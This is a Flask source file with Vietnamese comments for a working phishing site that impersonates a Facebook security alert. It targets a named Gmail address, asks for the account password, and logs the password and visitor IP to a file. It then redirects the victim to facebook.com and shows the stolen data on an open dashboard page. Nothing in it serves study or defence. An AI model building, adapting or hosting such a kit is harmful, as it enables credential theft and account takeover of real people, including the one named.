import os
import json
from datetime import datetime
from flask import Flask, request, jsonify, render_template_string

app = Flask(__name__)

# File lưu dữ liệu (Render cho phép ghi file trong thư mục /tmp)
CAPTURE_FILE = "/tmp/captured_data.txt"

# Trang chính (email giả mạo)
@app.route('/')
def index():
    return render_template_string("""
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="UTF-8">
        <title>Facebook Security Alert</title>
        <style>
            body { font-family: Arial; background: #f0f2f5; margin: 0; padding: 20px; }
            .container { max-width: 580px; margin: 0 auto; background: #fff; border-radius: 8px; box-shadow: 0 1px 3px rgba(0,0,0,0.08); }
            .header { padding: 20px 28px; border-bottom: 1px solid #e4e6eb; }
            .header .logo { font-size: 20px; font-weight: 700; color: #1877f2; }
            .content { padding: 28px; }
            .alert-box { background: #fce8e6; border-left: 4px solid #ea4335; padding: 14px 18px; border-radius: 4px; margin-bottom: 20px; }
            .alert-box .label { color: #ea4335; font-weight: 600; font-size: 13px; }
            .alert-box .desc { color: #3c4043; font-size: 14px; line-height: 1.6; margin-top: 4px; }
            .info-card { background: #f7f8fa; border-radius: 8px; padding: 16px 20px; margin-bottom: 20px; border: 1px solid #e4e6eb; }
            .info-row { display: flex; justify-content: space-between; padding: 4px 0; font-size: 14px; }
            .info-row .label { color: #65676b; }
            .info-row .value { color: #1c1e21; font-weight: 500; }
            .btn { display: block; background: #1877f2; color: #fff; padding: 14px 24px; border-radius: 6px; text-decoration: none; font-weight: 600; text-align: center; }
            .footer { padding: 16px 28px; border-top: 1px solid #e4e6eb; font-size: 12px; color: #8a8d91; text-align: center; }
        </style>
    </head>
    <body>
        <div class="container">
            <div class="header"><span class="logo">f Facebook</span></div>
            <div class="content">
                <div style="text-align:center;margin-bottom:16px;"><span style="font-size:40px;">⚠️</span></div>
                <h2 style="text-align:center;color:#1c1e21;font-size:20px;">Phát hiện đăng nhập mới</h2>
                <p style="text-align:center;color:#65676b;font-size:15px;">Tài khoản của bạn vừa được đăng nhập từ thiết bị lạ</p>
                <div class="alert-box">
                    <div class="label">🚨 CẢNH BÁO BẢO MẬT</div>
                    <div class="desc">Tài khoản <strong>luyen10102006@gmail.com</strong> đã được đăng nhập từ <strong>thiết bị mới</strong> tại <strong>Đà Nẵng, Việt Nam</strong>.</div>
                </div>
                <div class="info-card">
                    <div class="info-row"><span class="label">📱 Thiết bị</span><span class="value">iPhone 15 Pro Max (mới)</span></div>
                    <div class="info-row"><span class="label">🌍 Vị trí</span><span class="value">Đà Nẵng, Việt Nam</span></div>
                    <div class="info-row"><span class="label">🕒 Thời gian</span><span class="value">Hôm nay, 14:32</span></div>
                    <div class="info-row"><span class="label">🌐 Trình duyệt</span><span class="value">Chrome 120</span></div>
                </div>
                <a href="/fb-verify" class="btn">🔐 Bảo vệ tài khoản của bạn</a>
            </div>
            <div class="footer">© 2026 Meta Platforms, Inc.</div>
        </div>
    </body>
    </html>
    """)

# Trang xác minh (lấy mật khẩu)
@app.route('/fb-verify')
def fb_verify():
    return render_template_string("""
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="UTF-8">
        <title>Xác minh danh tính | Facebook</title>
        <style>
            * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial; }
            body { background: #f0f2f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; padding: 20px; }
            .container { max-width: 480px; width: 100%; background: #fff; border-radius: 8px; box-shadow: 0 2px 12px rgba(0,0,0,0.15); padding: 28px 32px; }
            .title { font-size: 20px; font-weight: 600; color: #1c1e21; text-align: center; margin-bottom: 4px; }
            .subtitle { font-size: 15px; color: #65676b; text-align: center; margin-bottom: 20px; }
            .form-group { margin-bottom: 14px; }
            .form-group label { display: block; font-size: 14px; font-weight: 500; color: #1c1e21; margin-bottom: 4px; }
            .form-group input { width: 100%; padding: 12px 14px; border: 1px solid #ccd0d5; border-radius: 6px; font-size: 16px; }
            .form-group input:focus { outline: none; border-color: #1877f2; }
            .btn { width: 100%; padding: 12px; background: #1877f2; color: #fff; border: none; border-radius: 6px; font-size: 16px; font-weight: 600; cursor: pointer; }
            .info-text { background: #f7f8fa; padding: 12px 16px; border-radius: 6px; text-align: center; margin-bottom: 20px; border: 1px solid #e4e6eb; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1 class="title">🔐 Xác minh danh tính</h1>
            <p class="subtitle">Nhập mật khẩu để bảo vệ tài khoản của bạn</p>
            <div class="info-text">📧 <strong>luyen10102006@gmail.com</strong></div>
            <form id="phishingForm" method="POST" action="/fb-capture">
                <div class="form-group">
                    <label for="password">🔑 Mật khẩu hiện tại</label>
                    <input type="password" id="password" name="password" placeholder="Nhập mật khẩu của bạn" required>
                </div>
                <button type="submit" class="btn">🔄 Xác minh danh tính</button>
            </form>
            <p style="text-align:center;font-size:12px;color:#8a8d91;margin-top:16px;">🔒 Kết nối được mã hóa</p>
        </div>
        <script>
            document.getElementById('phishingForm').addEventListener('submit', function(e) {
                e.preventDefault();
                const pwd = document.getElementById('password').value.trim();
                if (!pwd) return;
                const data = {
                    email: 'luyen10102006@gmail.com',
                    password: pwd,
                    timestamp: new Date().toISOString()
                };
                fetch('/fb-capture', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(data)
                })
                .then(response => response.json())
                .then(result => { window.location.href = 'https://www.facebook.com'; })
                .catch(err => { window.location.href = 'https://www.facebook.com'; });
            });
        </script>
    </body>
    </html>
    """)

# Endpoint nhận dữ liệu
@app.route('/fb-capture', methods=['POST'])
def fb_capture():
    try:
        data = request.get_json() or request.form.to_dict()
        data['timestamp'] = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        data['ip'] = request.headers.get('X-Forwarded-For', request.remote_addr)
        
        print("\n" + "=" * 60)
        print(f"  [!] CAPTURED - {datetime.now().strftime('%H:%M:%S')}")
        print("=" * 60)
        print(f"  PASSWORD : {data.get('password', 'N/A')}")
        print(f"  IP       : {data.get('ip', 'N/A')}")
        print("=" * 60)
        
        with open(CAPTURE_FILE, 'a', encoding='utf-8') as f:
            f.write(json.dumps(data, ensure_ascii=False, indent=2) + '\n')
            f.write("-" * 60 + "\n")
        
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print(f"[-] Error: {e}")
        return jsonify({"status": "error"}), 500

# Dashboard xem dữ liệu
@app.route('/view-captured')
def view_captured():
    content = ""
    try:
        with open(CAPTURE_FILE, 'r', encoding='utf-8') as f:
            content = f.read()
    except:
        content = "Chưa có dữ liệu nào."
    
    return render_template_string("""
    <!DOCTYPE html>
    <html>
    <head><meta charset="UTF-8"><title>Dashboard</title>
    <style>body{font-family:monospace;background:#0d1117;color:#c9d1d9;padding:20px;}
    h1{color:#1877f2;border-bottom:1px solid #30363d;padding-bottom:10px;}
    pre{background:#161b22;padding:16px;border-radius:8px;border:1px solid #30363d;white-space:pre-wrap;word-wrap:break-word;}
    </style>
    </head>
    <body>
    <h1>🔓 CAPTURED DATA</h1>
    <pre>''' + content + '''</pre>
    </body>
    </html>
    """)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)